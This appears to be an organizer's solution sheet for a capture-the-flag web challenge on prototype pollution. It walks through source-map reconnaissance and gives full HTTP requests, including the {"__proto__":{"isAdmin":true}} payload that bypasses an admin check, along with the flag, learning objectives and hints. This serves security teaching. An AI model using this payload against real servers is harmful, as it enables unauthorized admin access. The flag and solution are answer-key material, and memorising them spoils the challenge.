# ORGANIZER ONLY — SOLUTION

1. Browse the site and inspect its public static assets. The crew hint and asset directory lead to `assets/relay.bundle.js.map`.
2. Read `sourcesContent`. It discloses:
   - `POST /api/relay/merge`
   - required header `X-Relay-Mode: nightshift`
   - internal route `GET /ops/blackwall`
   - authorization check `req.session.isAdmin`
   - recursive nested merge behavior and legacy `__proto__` support.
3. The server creates a normal low-privilege runner session. The merge endpoint applies attacker-controlled JSON to `req.session.preferences` using an unsafe recursive merge. When the merge reaches the `__proto__` key, `target[key]` resolves to `Object.prototype`; recursively assigning `isAdmin: true` pollutes the shared prototype.
4. The session object inherits `isAdmin` from `Object.prototype`, so the Blackwall route's property check passes.

Example request (keep the same cookie jar/session between requests):

```http
POST /api/relay/merge HTTP/1.1
Host: localhost:3000
Content-Type: application/json
X-Relay-Mode: nightshift
Cookie: afterlife.sid=YOUR_SESSION_COOKIE

{"__proto__":{"isAdmin":true}}
```

Then request:

```http
GET /ops/blackwall HTTP/1.1
Host: localhost:3000
Cookie: afterlife.sid=YOUR_SESSION_COOKIE
```

Expected flag in the default local instance:

`OWASP{prototype_pollution_burns_the_blackwall}`

## Intended learning objectives

- Client-side artifact and source-map reconnaissance
- Recovering undocumented API contracts
- Understanding JavaScript prototype chains
- Exploiting prototype pollution through an unsafe recursive merge
- Chaining a low-privilege session into an authorization bypass

## Hints (progressive)

1. The browser downloads more than the page you can see.
2. A legacy compatibility layer documents a route that the UI never calls.
3. The merge function trusts nested keys. In JavaScript, not every property lookup is an own-property lookup.
